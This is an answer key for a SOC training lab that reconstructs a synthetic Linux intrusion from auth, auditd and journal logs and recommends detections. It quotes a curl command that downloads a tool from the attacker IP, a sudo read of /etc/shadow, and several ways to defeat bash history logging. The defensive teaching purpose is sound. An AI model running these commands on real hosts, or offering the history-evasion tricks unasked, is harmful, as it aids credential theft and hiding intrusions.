# Answers: Linux Endpoint Introduction

Course: SOC-200, Module 07. Worked solutions for the build-then-detect lab. Technique IDs follow
**MITRE ATT&CK Enterprise v16**. All live output is from the pinned `debian:12.8-slim` container;
all log analysis is of the synthetic set in `../lab/samples/` (invented for teaching — nothing was
captured from a real system). Container output (PIDs, inodes) will differ run to run; the *reasoning*
is what matters.

The incident the samples describe, in one sentence: the external actor **203.0.113.37** brute-forced
SSH into the public Linux host **web01** as **`deploy`** (a password login on a host that should be
key-only), then `sudo`-read `/etc/shadow`, pulled a tool with `curl`, installed `cron` persistence, and
appended a backdoor account to `/etc/passwd` — all attributable to `auid=1005` across the privilege
change.

---

## Exercise 1 — Enable and prove the telemetry

After `setup-endpoint.sh`:

1. `logger -p authpriv.info "soc200 test"` → `tail -n1 /var/log/auth.log` shows the line (facility
   `authpriv` is routed to `auth.log` on Debian). If it is empty, `rsyslogd` is not running — start it.
2. `ssh deploy@localhost` with a bad password then `Sup3rSecret!` produces, in `/var/log/auth.log`:
   `sshd[...]: Failed password for deploy from 127.0.0.1 ...` then `Accepted password for deploy ...`
   plus a `pam_unix(sshd:session): session opened` line.
3. `lastcomm deploy | head` lists recent commands **if** the kernel supports BSD process accounting.
   On Docker Desktop's LinuxKit kernel `accton` often fails; you confirm the absence by the message
   `setup-endpoint.sh` printed and by `lastcomm` reporting no accounting file.

**Why auditd/journald produced nothing in the container:** auditd needs the host-wide kernel audit
subsystem (`CAP_AUDIT_CONTROL`) and is not namespaced per container; journald needs `systemd` as PID 1,
which the slim image does not run (our PID 1 is `sleep infinity`). Both are expected-absent, not broken.

---

## Exercise 2 — Read the authentication log

1. **Brute force:** source **203.0.113.37**, 10:05:12–10:05:20. Accounts tried: `admin` and `root`
   (both logged as **`invalid user`** — the accounts do not exist on web01, a scan/spray tell), then
   three failures for the real account **`deploy`** (no `invalid user`, so the account exists and is
   being targeted). Tight, machine-paced interval from one external IP = **Brute Force `T1110`**
   (password guessing, `T1110.001`).
2. **Success:** `Accepted password for deploy from 203.0.113.37 port 40210 ssh2` at 10:05:22. The
   alarming property is the **method: `password`**. The 09:58 baseline login is `Accepted **publickey**
   … from 10.10.10.50` (internal CI). On a key-based host, *any* successful password auth — especially
   from an external IP seconds after a failure burst — is anomalous. → **Valid Accounts `T1078`**.
3. **Privilege escalation:** `sudo:   deploy : TTY=pts/0 ; … USER=root ; COMMAND=/usr/bin/cat
   /etc/shadow` at 10:06:40, with the paired `pam_unix(sudo:session): session opened for user root … by
   deploy(uid=1005)`. → **Sudo and Sudo Caching `T1548.003`**; reading shadow is **`T1003.008`**.

---

## Exercise 3 — Join and interpret auditd records

Run `python3 -I scripts/parse-audit.py samples/audit.log` to see events joined by serial.

1. **Shadow read:** serial **4524**, `key=shadow-access`, **`auid=1005`**, **`euid=0`**
   (`syscall=257` = `openat`, `exit=3` = the returned fd, with a PATH record for `/etc/shadow`,
   `mode=0100640`). Attribution: `euid=0` means the action ran *as root*, but **`auid=1005` is the login
   user `deploy`** — auditd's loginuid survives the `sudo`, so the root-level shadow read is pinned to
   the human `deploy`, not to "root." This is the field the auth log cannot give you once a session
   escalates.
2. **curl EXECVE** (serial 4531): `argc=5 a0="curl" a1="-s" a2="http://203.0.113.37/x/kthread" a3="-o"
   a4="/tmp/.kthreadd"` → `curl -s http://203.0.113.37/x/kthread -o /tmp/.kthreadd` (ingress tool
   transfer to a disguised, dot-hidden path named to look like the kernel `kthreadd`). → **Ingress Tool
   Transfer `T1105`**.
3. **PROCTITLE decode:** `echo 636174002F6574632F736861646F77 | xxd -r -p` →
   `cat/etc/shadow` with a NUL between the args, i.e. `cat /etc/shadow`. It matches the `exec`-keyed
   event serial **4523** (the `cat` execve) that sits alongside the 4524 shadow read.
4. **Events for `deploy`:** serials 4516/4517/4518 (login/session), 4522 (sudo USER_CMD), 4523+4524
   (cat/shadow), 4531 (curl), 4540+4541 (crontab), 4552 (tee → /etc/passwd). On a real host:
   **`ausearch -ua deploy -i`** (by loginuid), or `ausearch -k shadow-access` / `-k exec` by key.

---

## Exercise 4 — Live process inspection via `/proc`

With the `sleep 600` PID that `generate-benign.sh` printed (call it `$P`):

1. `cat /proc/$P/cmdline | tr '\0' ' '; echo` → `sleep 600` (the NULs separate argv; without the `tr`
   it looks like `sleep600`).
2. `grep -E '^(Name|PPid|Uid|Gid)' /proc/$P/status` → `Name: sleep`, `PPid:` the shell/script that
   launched it, and `Uid:  0  0  0  0` (real, effective, saved, fs) if started by root in the container.
3. If the binary were deleted after launch, `ls -l /proc/$P/exe` would show the target with a trailing
   **` (deleted)`**, yet still point at the real inode — so you can `cp /proc/$P/exe /evidence/x.bin` to
   recover the executable while the process lives. That is more trustworthy than `~/.bash_history`
   because `/proc` is kernel-maintained live state the suspect cannot edit, whereas history is a
   user-writable file that may be empty, stale, or forged.

---

## Exercise 5 — Process accounting vs. shell history

1. A command run as `deploy` appears in `lastcomm deploy` (e.g. `uname  deploy  pts/0  0.00 secs`).
   What `lastcomm` does **not** give you: the **arguments** — it records the command *name* only, so it
   shows `curl` ran but never the URL. auditd's EXECVE (Exercise 3) carries the full argv; that is why
   you pivot from pacct to auditd for the "what exactly did it do."
2. `cat /dev/null > ~/.bash_history` (or `unset HISTFILE`) then run a command: the command is gone from
   history, but `lastcomm deploy` still lists it — process accounting is kernel-driven and not
   user-editable, so it is the backstop when history is cleared.
3. Three ways to keep a command out of `~/.bash_history`: (a) `unset HISTFILE` / `export HISTSIZE=0`;
   (b) prefix the command with a space when `HISTCONTROL=ignorespace`; (c) use a non-bash shell
   (`sh`/`dash`) or `kill -9 $$` so the file is never flushed — also `ln -sf /dev/null ~/.bash_history`.
   → **Clear Command History `T1070.003`** / **Impair Defenses** when done to evade.

---

## Exercise 6 — Read the structured journal

1. `jq -r 'select(.SYSLOG_IDENTIFIER=="sshd") | "\((.__REALTIME_TIMESTAMP|tonumber)/1000000 |
   todate)  \(.MESSAGE)"' samples/journal.json` yields, in order:
   - 09:58:07 `Accepted publickey for deploy from 10.10.10.50 …` (baseline)
   - 10:05:12 `Failed password for invalid user admin from 203.0.113.37 …`
   - 10:05:16 `Failed password for deploy from 203.0.113.37 …`
   - 10:05:22 `Accepted password for deploy from 203.0.113.37 …`
   (`__REALTIME_TIMESTAMP` is microseconds since epoch — divide by 1e6 for seconds.)
2. The `auditd.service` entry `Audit daemon rotating log files` (10:10:20). Even at an informational
   priority, rotation/stop/restart of the audit daemon is a point where **audit records can be lost or
   deliberately flushed** — a log gap an attacker can hide actions in. Correlate it against the
   incident window and alert on `DAEMON_END`/unexpected rotation. (Here it is after the activity, a
   reminder to check for gaps.)
3. The journal is **structured**: you can filter on `_SYSTEMD_UNIT`, `_UID`, `_PID`, `_COMM` etc.
   directly (`journalctl _COMM=sudo _UID=1005`), where `auth.log` forces you to regex free text; the
   journal also normalises timestamps and binds each message to the emitting unit/PID.

---

## Exercise 7 — Capstone: correlate and recommend detection

Timeline (UTC, from `parse-audit.py samples/audit.log` + `auth.log`):

| UTC | Source | Stage | Technique ID | Evidence |
|-----|--------|-------|--------------|----------|
| 10:05:12–20 | auth.log / audit USER_AUTH | Brute Force | `T1110.001` | `Failed password` burst (invalid `admin`/`root`, then `deploy`) from 203.0.113.37 |
| 10:05:22 | auth.log / audit USER_LOGIN 4517 | Initial Access (Valid Accounts) | `T1078` | `Accepted **password** for deploy` from external IP; new `ses=57` |
| 10:06:40 | audit USER_CMD 4522 / auth `sudo` | Privilege Escalation | `T1548.003` | `sudo … cat /etc/shadow`, `auid=1005`→`euid=0` |
| 10:06:40 | audit 4524 `key=shadow-access` | Credential Access | `T1003.008` | `openat` of `/etc/shadow` (PATH record) |
| 10:07:15 | audit EXECVE 4531 | Command and Control / tool transfer | `T1105` | `curl -s http://203.0.113.37/x/kthread -o /tmp/.kthreadd` |
| 10:08:02 | audit 4540/4541 `key=cron` / auth crontab | Persistence | `T1053.003` | `crontab -e` writing `/var/spool/cron/crontabs/deploy` |
| 10:08:51 | audit 4552 `key=identity` / auth `sudo` | Persistence / Account Manipulation | `T1136.001` / `T1098` | `tee -a /etc/passwd` (backdoor account) |

**Incident summary (example).** Between 10:05 and 10:09 UTC on 2026-12-15, adversary infrastructure at
203.0.113.37 brute-forced SSH on the public host **web01** and logged in as **`deploy`** via *password*
(10:05:22) — anomalous on a host whose legitimate `deploy` logins use keys from the internal CI host
10.10.10.50. The session (`ses=57`, `auid=1005`) escalated via `sudo` to read `/etc/shadow`, downloaded
a tool to `/tmp/.kthreadd` with `curl`, installed a `cron` job for persistence, and appended a backdoor
account to `/etc/passwd`. All post-login actions are attributable to `auid=1005` despite running as
root. **Containment:** isolate web01, kill session 57 and disable `deploy`, remove the `cron` entry and
the rogue `/etc/passwd` line, rotate all credentials in `/etc/shadow`, block 203.0.113.37 at egress, and
preserve the host (and `/tmp/.kthreadd`) for IR.

**Detection recommendation.**
- Two auditd rules that catch the highest-value actions: `-w /etc/shadow -p wra -k shadow-access`
  (caught the credential-access read) and `-w /etc/passwd -p wa -k identity` (caught the backdoor
  append). A `-a always,exit -F arch=b64 -S execve -k exec` rule gives the `curl`/`crontab` execs.
- The single preventive `sshd` change: **`PasswordAuthentication no`** (key-only SSH, plus
  `PermitRootLogin no`) — the entire chain depended on a guessable password login, which key-only auth
  removes. `fail2ban` would additionally throttle the brute force.

---

## Self-check quiz

1. **On Linux, which field attributes a root action back to the human who logged in, and why does it
   beat `uid`/`euid`?** `auid` (loginuid): it is set at login and does not change across `sudo`/`su`,
   whereas `uid`/`euid` become 0 after escalation.

2. **One auditd event is several records. What ties them together?** The
   `msg=audit(<epoch>.<ms>:<serial>)` id — the `:serial` is shared by the SYSCALL, EXECVE, PATH, CWD,
   and PROCTITLE records of the same event. `ausearch -i` joins them.

3. **A successful SSH login is in the log. What one property most often distinguishes a suspicious one
   on a server?** The authentication **method** — a `password` login on a host where legitimate access
   is `publickey` (especially from an external IP) is anomalous.

4. **Where do auth events live on Debian vs RHEL?** `/var/log/auth.log` on Debian/Ubuntu;
   `/var/log/secure` on RHEL/CentOS/Fedora. Checking the wrong path reads as "no data."

5. **Why is `~/.bash_history` weak evidence? Name three defeats.** It is user-writable, has no
   timestamps by default, and is written only on clean exit. Defeats: `unset HISTFILE`, a leading space
   with `HISTCONTROL=ignorespace`, using `sh`/`dash` or `kill -9 $$` (also `ln -sf /dev/null`). Treat an
   empty history as a finding.

6. **What does process accounting give you that shell history does not, and what does it lack that
   auditd has?** It records *every* command (including scripted/non-interactive) and is not
   user-editable; it lacks **arguments** — command name only — which auditd's EXECVE provides.

7. **Name two things `/proc/<pid>/` tells you that no log does.** The live `exe` symlink (surviving
   deletion, recoverable), the exact `cmdline`, the process `environ`, and open `fd` sockets of a
   *running* process — ground truth that vanishes when it exits.

8. **Why does auditd not work inside an ordinary Docker container?** The kernel audit subsystem is
   host-wide and not namespaced per container; auditing needs `CAP_AUDIT_CONTROL` and would record the
   host, not the container. journald similarly needs `systemd` as PID 1.

9. **What is the purpose of the `-k` key on an audit rule?** It labels matching events so you can
   retrieve just them with `ausearch -k <key>` (e.g. `shadow-access`, `identity`, `exec`) — essential
   for triage at scale.

10. **Give two durable detections for the lab incident and why they beat blocking the attacker's IP.**
    A `-w /etc/shadow` read watch and key-only SSH (`PasswordAuthentication no`) detect/prevent the
    *behaviour* (credential access, password auth) regardless of source IP; blocking 203.0.113.37 is an
    IP-level control the attacker evades by rotating infrastructure in seconds.
